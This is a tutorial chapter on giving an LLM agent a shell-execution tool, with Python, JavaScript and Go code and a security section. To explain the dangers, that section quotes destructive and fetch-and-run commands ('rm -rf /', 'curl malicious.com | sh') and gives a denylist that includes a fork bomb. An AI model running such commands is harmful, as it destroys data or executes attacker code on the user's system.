# Level 3: Add Shell Execution

> Prerequisite: [Level 2 -- Add File Tools](02-level-2-add-file-tools.md)
>
> Next: [Level 4 -- Build a TUI](04-level-4-build-a-tui.md)

---

## Goal

Add an `execute` tool that runs shell commands via subprocess. This gives
your agent the ability to install packages, run tests, compile code, use
git, and interact with any command-line tool on the system.

After this level, your agent can not only read and edit code, but also
**run it** and see the output -- a massive capability upgrade.

---

## The Concept

An execute tool takes a command string, runs it as a shell process, captures
stdout and stderr, and returns the combined output to the LLM. The LLM can
then decide what to do based on the output (fix errors, run more commands, etc.).

```
LLM decides to run: "pytest tests/test_auth.py"
     |
     v
subprocess.run("pytest tests/test_auth.py", shell=True, capture_output=True)
     |
     v
stdout: "FAILED test_auth.py::test_login - AssertionError..."
stderr: ""
     |
     v
LLM sees the test failure, decides to edit the code, then re-runs tests
```

---

## Python Implementation

### Tool Schema

```python
EXECUTE_TOOL = {
    "name": "execute",
    "description": (
        "Run a shell command and return its output. "
        "Use this for running tests, installing packages, git operations, etc. "
        "Commands run with shell=True in a subprocess."
    ),
    "input_schema": {
        "type": "object",
        "properties": {
            "command": {
                "type": "string",
                "description": "The shell command to execute.",
            },
            "timeout": {
                "type": "integer",
                "description": "Timeout in seconds (default 300).",
                "default": 300,
            },
        },
        "required": ["command"],
    },
}
```

Add this to your `TOOLS` list from Level 2.

### Tool Implementation

```python
import subprocess

MAX_OUTPUT_SIZE = 100_000  # 100KB limit

def execute(command: str, timeout: int = 300) -> str:
    """Run a shell command and return combined stdout/stderr."""
    try:
        result = subprocess.run(
            command,
            shell=True,
            capture_output=True,
            text=True,
            timeout=timeout,
            cwd="/",  # or your project directory
        )

        # Combine stdout and stderr
        output = ""
        if result.stdout:
            output += result.stdout
        if result.stderr:
            if output:
                output += "\n"
            output += result.stderr

        # Truncate large outputs
        if len(output) > MAX_OUTPUT_SIZE:
            half = MAX_OUTPUT_SIZE // 2
            output = (
                output[:half]
                + f"\n\n... [truncated {len(output) - MAX_OUTPUT_SIZE} chars] ...\n\n"
                + output[-half:]
            )

        # Add exit code
        status = "succeeded" if result.returncode == 0 else "failed"
        output += f"\n[Command {status} with exit code {result.returncode}]"

        return output if output.strip() else "[Command completed with no output]"

    except subprocess.TimeoutExpired:
        return f"Error: Command timed out after {timeout} seconds."
    except Exception as e:
        return f"Error executing command: {e}"
```

### Key Design Decisions

**`shell=True`**: We pass commands through the shell so users can write
natural commands with pipes, redirects, and shell builtins (`ls | grep foo`,
`echo "hello" > file.txt`). The trade-off is security -- see below.

**`capture_output=True`**: Captures both stdout and stderr as strings.

**`timeout`**: Prevents runaway commands. 300 seconds (5 minutes) is a
reasonable default. Long-running processes like builds may need more.

**Output truncation**: Commands like `cat` on a large file can produce
megabytes of output. We cap at 100KB and show the first + last half with
a truncation marker. Deep Agents uses a similar approach with its
`tool_token_limit_before_evict` mechanism.

### Updating the Dispatch

```python
def dispatch_tool(name: str, args: dict) -> str:
    if name == "read_file":
        return read_file(args["file_path"])
    elif name == "write_file":
        return write_file(args["file_path"], args["content"])
    elif name == "edit_file":
        return edit_file(args["file_path"], args["old_string"],
                         args["new_string"], args.get("replace_all", False))
    elif name == "execute":
        return execute(args["command"], args.get("timeout", 300))
    return f"Error: Unknown tool: {name}"
```

---

## JavaScript Implementation

```javascript
import { execSync } from "child_process";

function execute(command, timeout = 300) {
  try {
    const output = execSync(command, {
      encoding: "utf-8",
      timeout: timeout * 1000,  // execSync uses milliseconds
      maxBuffer: 10 * 1024 * 1024,  // 10MB buffer
      stdio: ["pipe", "pipe", "pipe"],
    });
    return output || "[Command completed with no output]";
  } catch (error) {
    if (error.killed) {
      return `Error: Command timed out after ${timeout} seconds.`;
    }
    // execSync throws on non-zero exit codes
    let output = "";
    if (error.stdout) output += error.stdout;
    if (error.stderr) output += "\n" + error.stderr;
    output += `\n[Command failed with exit code ${error.status}]`;
    return output;
  }
}
```

For async execution, use the `execa` package instead:

```javascript
import { execa } from "execa";

async function execute(command, timeout = 300) {
  try {
    const { stdout, stderr } = await execa("sh", ["-c", command], {
      timeout: timeout * 1000,
    });
    return [stdout, stderr].filter(Boolean).join("\n")
      || "[Command completed with no output]";
  } catch (error) {
    return `Error: ${error.message}`;
  }
}
```

---

## Go Implementation

```go
package main

import (
    "context"
    "fmt"
    "os/exec"
    "time"
)

func execute(command string, timeoutSec int) string {
    ctx, cancel := context.WithTimeout(
        context.Background(),
        time.Duration(timeoutSec)*time.Second,
    )
    defer cancel()

    cmd := exec.CommandContext(ctx, "sh", "-c", command)
    output, err := cmd.CombinedOutput()

    if ctx.Err() == context.DeadlineExceeded {
        return fmt.Sprintf("Error: Command timed out after %d seconds.", timeoutSec)
    }
    if err != nil {
        if exitErr, ok := err.(*exec.ExitError); ok {
            return fmt.Sprintf("%s\n[Command failed with exit code %d]",
                string(output), exitErr.ExitCode())
        }
        return fmt.Sprintf("Error: %v", err)
    }

    result := string(output)
    if result == "" {
        return "[Command completed with no output]"
    }
    return result
}
```

---

## Security Considerations

Running arbitrary shell commands is **dangerous**. An LLM could execute
`rm -rf /`, `curl malicious.com | sh`, or exfiltrate data. Here are the
mitigation strategies, from simplest to most robust:

### 1. Command Denylists (Simplest)

Reject commands containing dangerous patterns:

```python
DENIED_PATTERNS = ["rm -rf /", "mkfs", "dd if=", ":(){:|:&};:"]

def execute_safe(command: str, timeout: int = 300) -> str:
    for pattern in DENIED_PATTERNS:
        if pattern in command:
            return f"Error: Command rejected (matches denied pattern: {pattern})"
    return execute(command, timeout)
```

### 2. Working Directory Restriction

Confine commands to a specific directory:

```python
result = subprocess.run(command, shell=True, capture_output=True,
                        text=True, timeout=timeout,
                        cwd="/path/to/project")  # restricted directory
```

### 3. Sandbox Backends (Production Grade)

Deep Agents uses a `SandboxBackendProtocol` that abstracts execution behind
a pluggable interface. Commands can be routed to Docker containers, cloud
sandboxes (Modal, Runloop, Daytona), or other isolated environments:

```python
# From Deep Agents: libs/deepagents/deepagents/backends/protocol.py
class SandboxBackendProtocol(BackendProtocol):
    def execute(self, command: str, timeout: int) -> ExecuteResponse: ...
    async def aexecute(self, command: str, timeout: int) -> ExecuteResponse: ...
```

The key insight: never trust the LLM to only run safe commands. The
execution boundary should be enforced at the infrastructure level, not
by filtering commands.

---

## Example Session

```
You: Run the tests in /tmp/myproject and fix any failures.

  [Tool: execute] -> "FAILED test_math.py::test_divide - ZeroDivisionError"
  [Tool: read_file] -> (reads math_utils.py)
  [Tool: edit_file] -> "Successfully replaced 1 occurrence(s)"
  [Tool: execute] -> "All 5 tests passed!"
```

The agent read-edit-test loop is the most common agentic pattern: read code,
diagnose a problem, make a fix, verify the fix works.

---

## What You Learned

1. **Subprocess execution**: `subprocess.run()` with `shell=True` and `capture_output=True`.
2. **Timeout handling**: Prevent runaway commands with configurable timeouts.
3. **Output truncation**: Cap output size so it fits in the LLM context window.
4. **Security boundaries**: From denylists (basic) to sandbox backends (production).

---

## Package Reference

| Language   | Package                    | Notes                                    |
|------------|---------------------------|------------------------------------------|
| Python     | `subprocess` (stdlib)     | `subprocess.run(shell=True)`             |
| JavaScript | `child_process` (stdlib)  | `execSync()` or use `execa` for async    |
| JavaScript | `execa` (npm)             | Modern async process execution           |
| Go         | `os/exec` (stdlib)        | `exec.CommandContext()` for timeouts     |

---

> Next: [Level 4 -- Build a TUI](04-level-4-build-a-tui.md)